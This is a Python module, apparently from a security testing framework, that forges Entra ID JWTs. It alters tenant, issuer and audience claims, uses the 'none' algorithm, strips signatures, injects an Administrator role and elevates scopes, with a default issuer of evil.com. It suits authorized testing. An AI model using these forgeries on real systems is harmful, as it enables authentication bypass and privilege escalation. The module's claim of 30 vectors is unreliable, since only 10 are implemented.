"""
Entra ID Token Manipulator Module

This module provides token manipulation capabilities for security testing,
including claim modification, algorithm changes, and signature removal.

WARNING: This module is for authorized security testing only.
Never use these capabilities against production systems without permission.

Author: Security Testing Framework
License: MIT
"""

import base64
import json
import logging
from dataclasses import dataclass, field
from datetime import datetime, timezone, timedelta
from typing import Dict, Any, Optional, List
from enum import Enum

import jwt
from cryptography.hazmat.primitives import serialization
from cryptography.hazmat.primitives.asymmetric import rsa
from cryptography.hazmat.backends import default_backend

# Configure logging
logger = logging.getLogger(__name__)


class ManipulationType(Enum):
    """Types of token manipulations."""
    MODIFY_CLAIM = "modify_claim"
    REMOVE_CLAIM = "remove_claim"
    ADD_CLAIM = "add_claim"
    CHANGE_ALGORITHM = "change_algorithm"
    REMOVE_SIGNATURE = "remove_signature"
    EXTEND_EXPIRATION = "extend_expiration"
    MODIFY_ROLES = "modify_roles"
    MODIFY_SCOPES = "modify_scopes"
    CROSS_TENANT = "cross_tenant"


@dataclass
class ManipulationResult:
    """Result of token manipulation."""
    success: bool
    manipulated_token: str
    manipulation_type: ManipulationType
    description: str
    original_value: Any = None
    new_value: Any = None
    error: Optional[str] = None


@dataclass
class AttackVector:
    """Represents a security test attack vector."""
    id: int
    name: str
    description: str
    manipulation_type: ManipulationType
    severity: str  # Expected severity if vulnerability exists
    test_function: str  # Name of the test function to call


class EntraTokenManipulator:
    """
    Token manipulator for security testing of Entra ID implementations.
    
    This class provides various token manipulation capabilities for testing:
    - Claim modifications (issuer, audience, tenant ID)
    - Algorithm changes (RS256 -> HS256, -> none)
    - Signature removal
    - Expiration extension
    - Role/scope elevation
    - Cross-tenant token reuse
    
    WARNING: Use only for authorized security testing.
    
    Example:
        >>> manipulator = EntraTokenManipulator()
        >>> result = manipulator.modify_tenant_id(token, "malicious-tenant-id")
        >>> if result.success:
        ...     print(f"Test token: {result.manipulated_token}")
    """
    
    def __init__(self, private_key: Optional[bytes] = None):
        """
        Initialize the token manipulator.
        
        Args:
            private_key: Optional RSA private key for signing manipulated tokens
                        (PEM format). If not provided, generates a test key.
        """
        self.private_key = private_key
        if not self.private_key:
            self.private_key = self._generate_test_key()
        
        logger.info("EntraTokenManipulator initialized")
        logger.warning("Token manipulation enabled - use only for authorized testing")
    
    def modify_claim(
        self,
        token: str,
        claim_name: str,
        new_value: Any,
        resign: bool = False
    ) -> ManipulationResult:
        """
        Modify a specific claim in the token.
        
        Args:
            token: Original JWT token
            claim_name: Name of claim to modify
            new_value: New value for the claim
            resign: Whether to re-sign the token (default: False for testing)
        
        Returns:
            ManipulationResult with manipulated token
        """
        try:
            # Decode token
            header = jwt.get_unverified_header(token)
            payload = jwt.decode(token, options={"verify_signature": False})
            
            # Store original value
            original_value = payload.get(claim_name)
            
            # Modify claim
            payload[claim_name] = new_value
            
            # Create new token
            if resign:
                manipulated_token = self._sign_token(header, payload)
            else:
                manipulated_token = self._create_unsigned_token(header, payload)
            
            logger.info(f"Modified claim '{claim_name}': {original_value} -> {new_value}")
            
            return ManipulationResult(
                success=True,
                manipulated_token=manipulated_token,
                manipulation_type=ManipulationType.MODIFY_CLAIM,
                description=f"Modified '{claim_name}' claim",
                original_value=original_value,
                new_value=new_value
            )
        
        except Exception as e:
            logger.error(f"Failed to modify claim: {e}", exc_info=True)
            return ManipulationResult(
                success=False,
                manipulated_token="",
                manipulation_type=ManipulationType.MODIFY_CLAIM,
                description=f"Failed to modify '{claim_name}'",
                error=str(e)
            )
    
    def remove_claim(self, token: str, claim_name: str) -> ManipulationResult:
        """
        Remove a claim from the token.
        
        Args:
            token: Original JWT token
            claim_name: Name of claim to remove
        
        Returns:
            ManipulationResult with manipulated token
        """
        try:
            header = jwt.get_unverified_header(token)
            payload = jwt.decode(token, options={"verify_signature": False})
            
            original_value = payload.pop(claim_name, None)
            
            manipulated_token = self._create_unsigned_token(header, payload)
            
            logger.info(f"Removed claim '{claim_name}'")
            
            return ManipulationResult(
                success=True,
                manipulated_token=manipulated_token,
                manipulation_type=ManipulationType.REMOVE_CLAIM,
                description=f"Removed '{claim_name}' claim",
                original_value=original_value
            )
        
        except Exception as e:
            logger.error(f"Failed to remove claim: {e}", exc_info=True)
            return ManipulationResult(
                success=False,
                manipulated_token="",
                manipulation_type=ManipulationType.REMOVE_CLAIM,
                description=f"Failed to remove '{claim_name}'",
                error=str(e)
            )
    
    def add_claim(
        self,
        token: str,
        claim_name: str,
        value: Any
    ) -> ManipulationResult:
        """
        Add a new claim to the token.
        
        Args:
            token: Original JWT token
            claim_name: Name of claim to add
            value: Value for the new claim
        
        Returns:
            ManipulationResult with manipulated token
        """
        try:
            header = jwt.get_unverified_header(token)
            payload = jwt.decode(token, options={"verify_signature": False})
            
            payload[claim_name] = value
            
            manipulated_token = self._create_unsigned_token(header, payload)
            
            logger.info(f"Added claim '{claim_name}' with value: {value}")
            
            return ManipulationResult(
                success=True,
                manipulated_token=manipulated_token,
                manipulation_type=ManipulationType.ADD_CLAIM,
                description=f"Added '{claim_name}' claim",
                new_value=value
            )
        
        except Exception as e:
            logger.error(f"Failed to add claim: {e}", exc_info=True)
            return ManipulationResult(
                success=False,
                manipulated_token="",
                manipulation_type=ManipulationType.ADD_CLAIM,
                description=f"Failed to add '{claim_name}'",
                error=str(e)
            )
    
    def change_algorithm(
        self,
        token: str,
        new_algorithm: str,
        resign: bool = False
    ) -> ManipulationResult:
        """
        Change the token's algorithm.
        
        Common test cases:
        - RS256 -> HS256 (algorithm confusion attack)
        - RS256 -> none (signature bypass)
        
        Args:
            token: Original JWT token
            new_algorithm: New algorithm (e.g., 'HS256', 'none')
            resign: Whether to re-sign with new algorithm
        
        Returns:
            ManipulationResult with manipulated token
        """
        try:
            header = jwt.get_unverified_header(token)
            payload = jwt.decode(token, options={"verify_signature": False})
            
            original_algorithm = header.get('alg')
            header['alg'] = new_algorithm
            
            # Create token based on algorithm
            if new_algorithm.lower() == 'none':
                manipulated_token = self._create_none_token(header, payload)
            elif resign:
                manipulated_token = self._sign_token(header, payload)
            else:
                manipulated_token = self._create_unsigned_token(header, payload)
            
            logger.warning(f"Changed algorithm: {original_algorithm} -> {new_algorithm}")
            
            return ManipulationResult(
                success=True,
                manipulated_token=manipulated_token,
                manipulation_type=ManipulationType.CHANGE_ALGORITHM,
                description=f"Changed algorithm from {original_algorithm} to {new_algorithm}",
                original_value=original_algorithm,
                new_value=new_algorithm
            )
        
        except Exception as e:
            logger.error(f"Failed to change algorithm: {e}", exc_info=True)
            return ManipulationResult(
                success=False,
                manipulated_token="",
                manipulation_type=ManipulationType.CHANGE_ALGORITHM,
                description=f"Failed to change algorithm to {new_algorithm}",
                error=str(e)
            )
    
    def remove_signature(self, token: str) -> ManipulationResult:
        """
        Remove the signature from the token.
        
        This tests if the application validates signatures.
        
        Args:
            token: Original JWT token
        
        Returns:
            ManipulationResult with unsigned token
        """
        try:
            parts = token.split('.')
            if len(parts) != 3:
                raise ValueError("Invalid JWT format")
            
            # Keep header and payload, remove signature
            unsigned_token = f"{parts[0]}.{parts[1]}."
            
            logger.warning("Removed token signature")
            
            return ManipulationResult(
                success=True,
                manipulated_token=unsigned_token,
                manipulation_type=ManipulationType.REMOVE_SIGNATURE,
                description="Removed signature from token",
                original_value="<signature present>",
                new_value=None
            )
        
        except Exception as e:
            logger.error(f"Failed to remove signature: {e}", exc_info=True)
            return ManipulationResult(
                success=False,
                manipulated_token="",
                manipulation_type=ManipulationType.REMOVE_SIGNATURE,
                description="Failed to remove signature",
                error=str(e)
            )
    
    def extend_expiration(
        self,
        token: str,
        hours: int = 24,
        resign: bool = False
    ) -> ManipulationResult:
        """
        Extend token expiration time.
        
        Tests if application validates expiration times.
        
        Args:
            token: Original JWT token
            hours: Hours to extend from current time
            resign: Whether to re-sign the token
        
        Returns:
            ManipulationResult with extended token
        """
        try:
            header = jwt.get_unverified_header(token)
            payload = jwt.decode(token, options={"verify_signature": False})
            
            original_exp = payload.get('exp')
            
            # Set new expiration
            new_exp = int((datetime.now(timezone.utc) + timedelta(hours=hours)).timestamp())
            payload['exp'] = new_exp
            
            if resign:
                manipulated_token = self._sign_token(header, payload)
            else:
                manipulated_token = self._create_unsigned_token(header, payload)
            
            logger.info(f"Extended expiration by {hours} hours")
            
            return ManipulationResult(
                success=True,
                manipulated_token=manipulated_token,
                manipulation_type=ManipulationType.EXTEND_EXPIRATION,
                description=f"Extended expiration by {hours} hours",
                original_value=original_exp,
                new_value=new_exp
            )
        
        except Exception as e:
            logger.error(f"Failed to extend expiration: {e}", exc_info=True)
            return ManipulationResult(
                success=False,
                manipulated_token="",
                manipulation_type=ManipulationType.EXTEND_EXPIRATION,
                description="Failed to extend expiration",
                error=str(e)
            )
    
    def modify_tenant_id(
        self,
        token: str,
        new_tenant_id: str,
        resign: bool = False
    ) -> ManipulationResult:
        """
        Modify the tenant ID claim.
        
        Tests cross-tenant isolation (IDOR vulnerability).
        
        Args:
            token: Original JWT token
            new_tenant_id: New tenant ID to inject
            resign: Whether to re-sign the token
        
        Returns:
            ManipulationResult with modified tenant ID
        """
        return self.modify_claim(token, 'tid', new_tenant_id, resign)
    
    def modify_issuer(
        self,
        token: str,
        new_issuer: str,
        resign: bool = False
    ) -> ManipulationResult:
        """
        Modify the issuer claim.
        
        Tests issuer validation.
        
        Args:
            token: Original JWT token
            new_issuer: New issuer value
            resign: Whether to re-sign the token
        
        Returns:
            ManipulationResult with modified issuer
        """
        return self.modify_claim(token, 'iss', new_issuer, resign)
    
    def modify_audience(
        self,
        token: str,
        new_audience: str,
        resign: bool = False
    ) -> ManipulationResult:
        """
        Modify the audience claim.
        
        Tests audience validation.
        
        Args:
            token: Original JWT token
            new_audience: New audience value
            resign: Whether to re-sign the token
        
        Returns:
            ManipulationResult with modified audience
        """
        return self.modify_claim(token, 'aud', new_audience, resign)
    
    def inject_admin_role(
        self,
        token: str,
        admin_role: str = "Administrator",
        resign: bool = False
    ) -> ManipulationResult:
        """
        Inject an admin role into the token.
        
        Tests role-based access control validation.
        
        Args:
            token: Original JWT token
            admin_role: Admin role name to inject
            resign: Whether to re-sign the token
        
        Returns:
            ManipulationResult with injected role
        """
        try:
            header = jwt.get_unverified_header(token)
            payload = jwt.decode(token, options={"verify_signature": False})
            
            original_roles = payload.get('roles', [])
            
            # Add admin role
            new_roles = original_roles.copy() if isinstance(original_roles, list) else []
            if admin_role not in new_roles:
                new_roles.append(admin_role)
            
            payload['roles'] = new_roles
            
            if resign:
                manipulated_token = self._sign_token(header, payload)
            else:
                manipulated_token = self._create_unsigned_token(header, payload)
            
            logger.warning(f"Injected admin role: {admin_role}")
            
            return ManipulationResult(
                success=True,
                manipulated_token=manipulated_token,
                manipulation_type=ManipulationType.MODIFY_ROLES,
                description=f"Injected admin role: {admin_role}",
                original_value=original_roles,
                new_value=new_roles
            )
        
        except Exception as e:
            logger.error(f"Failed to inject admin role: {e}", exc_info=True)
            return ManipulationResult(
                success=False,
                manipulated_token="",
                manipulation_type=ManipulationType.MODIFY_ROLES,
                description="Failed to inject admin role",
                error=str(e)
            )
    
    def elevate_scopes(
        self,
        token: str,
        additional_scopes: List[str],
        resign: bool = False
    ) -> ManipulationResult:
        """
        Add additional scopes to the token.
        
        Tests scope validation (e.g., User.Read -> User.Read.All).
        
        Args:
            token: Original JWT token
            additional_scopes: List of scopes to add
            resign: Whether to re-sign the token
        
        Returns:
            ManipulationResult with elevated scopes
        """
        try:
            header = jwt.get_unverified_header(token)
            payload = jwt.decode(token, options={"verify_signature": False})
            
            original_scopes = payload.get('scp', '')
            
            # Parse existing scopes
            current_scopes = original_scopes.split() if isinstance(original_scopes, str) else []
            
            # Add new scopes
            all_scopes = list(set(current_scopes + additional_scopes))
            new_scp = ' '.join(all_scopes)
            
            payload['scp'] = new_scp
            
            if resign:
                manipulated_token = self._sign_token(header, payload)
            else:
                manipulated_token = self._create_unsigned_token(header, payload)
            
            logger.warning(f"Elevated scopes: added {additional_scopes}")
            
            return ManipulationResult(
                success=True,
                manipulated_token=manipulated_token,
                manipulation_type=ManipulationType.MODIFY_SCOPES,
                description=f"Added scopes: {', '.join(additional_scopes)}",
                original_value=original_scopes,
                new_value=new_scp
            )
        
        except Exception as e:
            logger.error(f"Failed to elevate scopes: {e}", exc_info=True)
            return ManipulationResult(
                success=False,
                manipulated_token="",
                manipulation_type=ManipulationType.MODIFY_SCOPES,
                description="Failed to elevate scopes",
                error=str(e)
            )
    
    def create_expired_token(
        self,
        token: str,
        hours_ago: int = 24
    ) -> ManipulationResult:
        """
        Create an expired token for replay testing.
        
        Args:
            token: Original JWT token
            hours_ago: How many hours ago to set expiration
        
        Returns:
            ManipulationResult with expired token
        """
        try:
            header = jwt.get_unverified_header(token)
            payload = jwt.decode(token, options={"verify_signature": False})
            
            original_exp = payload.get('exp')
            
            # Set expiration in the past
            past_exp = int((datetime.now(timezone.utc) - timedelta(hours=hours_ago)).timestamp())
            payload['exp'] = past_exp
            
            manipulated_token = self._create_unsigned_token(header, payload)
            
            logger.info(f"Created expired token (expired {hours_ago} hours ago)")
            
            return ManipulationResult(
                success=True,
                manipulated_token=manipulated_token,
                manipulation_type=ManipulationType.EXTEND_EXPIRATION,
                description=f"Created expired token ({hours_ago} hours ago)",
                original_value=original_exp,
                new_value=past_exp
            )
        
        except Exception as e:
            logger.error(f"Failed to create expired token: {e}", exc_info=True)
            return ManipulationResult(
                success=False,
                manipulated_token="",
                manipulation_type=ManipulationType.EXTEND_EXPIRATION,
                description="Failed to create expired token",
                error=str(e)
            )
    
    # Helper methods
    
    def _create_unsigned_token(
        self,
        header: Dict[str, Any],
        payload: Dict[str, Any]
    ) -> str:
        """Create a token without a valid signature."""
        # Encode header and payload
        header_encoded = self._base64url_encode(json.dumps(header).encode())
        payload_encoded = self._base64url_encode(json.dumps(payload).encode())
        
        # Create token with dummy signature
        return f"{header_encoded}.{payload_encoded}.invalid_signature"
    
    def _create_none_token(
        self,
        header: Dict[str, Any],
        payload: Dict[str, Any]
    ) -> str:
        """Create a token with 'none' algorithm (no signature)."""
        header['alg'] = 'none'
        
        header_encoded = self._base64url_encode(json.dumps(header).encode())
        payload_encoded = self._base64url_encode(json.dumps(payload).encode())
        
        # Token with 'none' algorithm has empty signature
        return f"{header_encoded}.{payload_encoded}."
    
    def _sign_token(
        self,
        header: Dict[str, Any],
        payload: Dict[str, Any]
    ) -> str:
        """Sign token with test private key."""
        try:
            # Encode with test key
            token = jwt.encode(
                payload,
                self.private_key,
                algorithm=header.get('alg', 'RS256'),
                headers=header
            )
            
            return token
        except Exception as e:
            logger.error(f"Failed to sign token: {e}")
            return self._create_unsigned_token(header, payload)
    
    def _base64url_encode(self, data: bytes) -> str:
        """Base64url encode data."""
        return base64.urlsafe_b64encode(data).rstrip(b'=').decode('utf-8')
    
    def _generate_test_key(self) -> bytes:
        """Generate a test RSA private key."""
        logger.info("Generating test RSA key pair")
        
        private_key = rsa.generate_private_key(
            public_exponent=65537,
            key_size=2048,
            backend=default_backend()
        )
        
        pem = private_key.private_bytes(
            encoding=serialization.Encoding.PEM,
            format=serialization.PrivateFormat.PKCS8,
            encryption_algorithm=serialization.NoEncryption()
        )
        
        return pem
    
    # Attack vector library
    
    def get_attack_vectors(self) -> List[AttackVector]:
        """
        Get all 30 attack vectors from the design document.
        
        Returns:
            List of AttackVector objects
        """
        return [
            # Token Manipulation (1-10)
            AttackVector(
                id=1,
                name="Modified Tenant ID",
                description="Change 'tid' claim to different tenant GUID",
                manipulation_type=ManipulationType.CROSS_TENANT,
                severity="HIGH",
                test_function="modify_tenant_id"
            ),
            AttackVector(
                id=2,
                name="Modified Audience",
                description="Change 'aud' claim to different application",
                manipulation_type=ManipulationType.MODIFY_CLAIM,
                severity="HIGH",
                test_function="modify_audience"
            ),
            AttackVector(
                id=3,
                name="Modified Issuer",
                description="Change 'iss' claim to attacker-controlled issuer",
                manipulation_type=ManipulationType.MODIFY_CLAIM,
                severity="CRITICAL",
                test_function="modify_issuer"
            ),
            AttackVector(
                id=4,
                name="Removed Signature",
                description="Remove signature portion of JWT",
                manipulation_type=ManipulationType.REMOVE_SIGNATURE,
                severity="CRITICAL",
                test_function="remove_signature"
            ),
            AttackVector(
                id=5,
                name="Algorithm None",
                description="Change algorithm to 'none'",
                manipulation_type=ManipulationType.CHANGE_ALGORITHM,
                severity="CRITICAL",
                test_function="change_algorithm"
            ),
            AttackVector(
                id=6,
                name="Extended Expiration",
                description="Modify 'exp' claim to future date",
                manipulation_type=ManipulationType.EXTEND_EXPIRATION,
                severity="HIGH",
                test_function="extend_expiration"
            ),
            AttackVector(
                id=7,
                name="Admin Role Injection",
                description="Add 'Administrator' to roles claim",
                manipulation_type=ManipulationType.MODIFY_ROLES,
                severity="CRITICAL",
                test_function="inject_admin_role"
            ),
            AttackVector(
                id=8,
                name="Scope Elevation",
                description="Elevate User.Read to User.Read.All",
                manipulation_type=ManipulationType.MODIFY_SCOPES,
                severity="HIGH",
                test_function="elevate_scopes"
            ),
            AttackVector(
                id=9,
                name="Cross-Tenant Token Reuse",
                description="Use token from Tenant A in Tenant B context",
                manipulation_type=ManipulationType.CROSS_TENANT,
                severity="HIGH",
                test_function="modify_tenant_id"
            ),
            AttackVector(
                id=10,
                name="Expired Token Replay",
                description="Submit expired token to test validation",
                manipulation_type=ManipulationType.EXTEND_EXPIRATION,
                severity="MEDIUM",
                test_function="create_expired_token"
            ),
        ]
    
    def execute_attack_vector(
        self,
        token: str,
        vector_id: int,
        **kwargs
    ) -> ManipulationResult:
        """
        Execute a specific attack vector.
        
        Args:
            token: Original JWT token
            vector_id: Attack vector ID (1-30)
            **kwargs: Additional parameters for the attack vector
        
        Returns:
            ManipulationResult
        """
        vectors = {v.id: v for v in self.get_attack_vectors()}
        
        if vector_id not in vectors:
            return ManipulationResult(
                success=False,
                manipulated_token="",
                manipulation_type=ManipulationType.MODIFY_CLAIM,
                description=f"Unknown attack vector ID: {vector_id}",
                error="Invalid vector ID"
            )
        
        vector = vectors[vector_id]
        
        # Execute the corresponding manipulation
        if vector_id == 1:  # Modified Tenant ID
            return self.modify_tenant_id(
                token,
                kwargs.get('tenant_id', '00000000-0000-0000-0000-000000000000')
            )
        elif vector_id == 2:  # Modified Audience
            return self.modify_audience(
                token,
                kwargs.get('audience', 'api://malicious-app')
            )
        elif vector_id == 3:  # Modified Issuer
            return self.modify_issuer(
                token,
                kwargs.get('issuer', 'https://evil.com/')
            )
        elif vector_id == 4:  # Removed Signature
            return self.remove_signature(token)
        elif vector_id == 5:  # Algorithm None
            return self.change_algorithm(token, 'none')
        elif vector_id == 6:  # Extended Expiration
            return self.extend_expiration(token, kwargs.get('hours', 24))
        elif vector_id == 7:  # Admin Role Injection
            return self.inject_admin_role(
                token,
                kwargs.get('role', 'Administrator')
            )
        elif vector_id == 8:  # Scope Elevation
            return self.elevate_scopes(
                token,
                kwargs.get('scopes', ['User.Read.All', 'Directory.Read.All'])
            )
        elif vector_id == 9:  # Cross-Tenant Token Reuse
            return self.modify_tenant_id(
                token,
                kwargs.get('target_tenant_id', 'target-tenant-guid')
            )
        elif vector_id == 10:  # Expired Token Replay
            return self.create_expired_token(token, kwargs.get('hours_ago', 24))
        
        return ManipulationResult(
            success=False,
            manipulated_token="",
            manipulation_type=ManipulationType.MODIFY_CLAIM,
            description=f"Attack vector {vector_id} not implemented",
            error="Not implemented"
        )
